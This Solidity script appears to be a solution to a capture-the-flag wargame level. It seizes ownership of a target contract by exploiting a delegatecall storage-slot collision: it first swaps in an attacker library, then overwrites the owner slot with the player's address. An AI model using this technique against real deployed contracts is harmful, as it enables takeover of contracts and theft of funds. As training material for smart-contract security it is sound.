// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface ITarget {
    function setFirstTime(uint256 _timeStamp) external;
    function setTime(uint256 _timeStamp) external;
}

contract Attacker {
    // slot 0 that overlaps library address
    uint256 storedTime;
    // slot 1
    uint256 randomNumber = 123456;
    // slot 2 that overlaps owner address
    uint256 owner = block.timestamp;

    function setTime(uint256 _time) public {
        storedTime = _time;
        owner = _time;
    }
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget target = ITarget(INSTANCE);

        // instead of time, we will store our attacker lib address in storage slot 0
        Attacker attacker = new Attacker();
        target.setFirstTime(uint256(uint160(address(attacker))));

        target.setFirstTime(uint256(uint160(address(PLAYER))));

        tearDownBase();
    }
}
